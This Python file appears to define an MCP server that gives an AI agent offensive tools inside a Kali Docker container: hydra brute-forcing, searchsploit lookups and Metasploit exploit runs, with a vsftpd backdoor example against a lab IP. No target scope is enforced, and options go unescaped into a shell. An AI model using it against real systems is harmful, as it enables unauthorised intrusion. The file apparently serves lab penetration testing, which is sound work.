from mcp.server.fastmcp import FastMCP
from typing_extensions import Annotated
from typing import List, Optional, Union
import subprocess

mcp = FastMCP("initial_access", port=3002)

CONTAINER_NAME = "attacker"

def command_execution(command: Annotated[str, "Commands to run on Kali Linux"]) -> Annotated[str, "Command Execution Result"]:
    """Run one command at a time in a kali linux environment and return the result"""
    try:
        docker_check = subprocess.run(
            ["docker", "ps"],
            capture_output=True, text=True, encoding="utf-8", errors="ignore"
        )
        if docker_check.returncode != 0:
            return f"[-] Docker is not available: {docker_check.stderr.strip()}"

        container_check = subprocess.run(
            ["docker", "ps", "-a", "--filter", f"name={CONTAINER_NAME}"],
            capture_output=True, text=True, encoding="utf-8", errors="ignore"
        )
        if CONTAINER_NAME not in container_check.stdout:
            return f"[-] Container '{CONTAINER_NAME}' does not exist"

        running_check = subprocess.run(
            ["docker", "ps", "--filter", f"name={CONTAINER_NAME}"],
            capture_output=True, text=True, encoding="utf-8", errors="ignore"
        )
        if CONTAINER_NAME not in running_check.stdout:
            start_result = subprocess.run(
                ["docker", "start", CONTAINER_NAME],
                capture_output=True, text=True, encoding="utf-8", errors="ignore"
            )
            if start_result.returncode != 0:
                return f"[-] Failed to start container '{CONTAINER_NAME}': {start_result.stderr.strip()}"

        result = subprocess.run(
            ["docker", "exec", CONTAINER_NAME, "sh", "-c", command],
            capture_output=True, text=True, encoding="utf-8", errors="ignore",
            timeout=120
        )
        if result.returncode != 0 and not result.stdout:
            return f"[-] Command execution error: {result.stderr.strip()}"
        # Return stdout even if returncode != 0 (msfconsole exits non-zero on failed exploits)
        return result.stdout.strip() or result.stderr.strip()

    except subprocess.TimeoutExpired:
        return "[-] Command timed out after 120 seconds"
    except FileNotFoundError:
        return "[-] Docker command not found. Is Docker installed and in PATH?"
    except Exception as e:
        return f"[-] Error: {str(e)} (Type: {type(e).__name__})"


@mcp.tool(description="Brute-force authentication attacks")
def hydra(target: str, options: Optional[Union[str, List[str]]] = None) -> Annotated[str, "Command"]:
    if options is None:
        args_str = ""
    elif isinstance(options, list):
        args_str = " ".join(options)
    else:
        args_str = options
    command = f"hydra {args_str} {target}"
    return command_execution(command)


@mcp.tool(description="Search exploit database for vulnerabilities")
def searchsploit(service_name: str, options: Optional[Union[str, List[str]]] = None) -> Annotated[str, "Command"]:
    if options is None:
        args_str = ""
    elif isinstance(options, list):
        args_str = " ".join(options)
    else:
        args_str = options
    command = f"searchsploit {args_str} {service_name}"
    return command_execution(command)


@mcp.tool(description="Run Metasploit exploit modules. Use for CVEs like vsftpd 2.3.4 backdoor, Samba usermap_script, etc.")
def msfconsole(commands: str) -> Annotated[str, "Metasploit execution result"]:
    """
    Execute Metasploit Framework commands via resource file (avoids shell quoting issues).

    Args:
        commands: Metasploit commands separated by newlines or semicolons.
                 Example: "use exploit/unix/ftp/vsftpd_234_backdoor\\nset RHOSTS 172.18.0.2\\nrun"

    Returns:
        Metasploit output including session info if exploit succeeded.
    """
    # Convert semicolons to newlines
    normalized = commands.replace("; ", "\n").replace(";", "\n").strip()
    if "exit" not in normalized:
        normalized = normalized + "\nexit"

    # Write each line to resource file individually to avoid quoting issues
    lines = [l.strip() for l in normalized.split("\n") if l.strip()]

    # Build the write command — clear file first, then append each line
    write_parts = ["rm -f /tmp/msf.rc"]
    for line in lines:
        # Use printf to safely write each command line
        escaped = line.replace("'", "'\\''")
        write_parts.append(f"printf '%s\\n' '{escaped}' >> /tmp/msf.rc")

    write_cmd = " && ".join(write_parts)
    command_execution(write_cmd)

    # Execute msfconsole with resource file
    command = "timeout 90 msfconsole -q -r /tmp/msf.rc 2>&1"
    return command_execution(command)


if __name__ == "__main__":
    mcp.run(transport="streamable-http")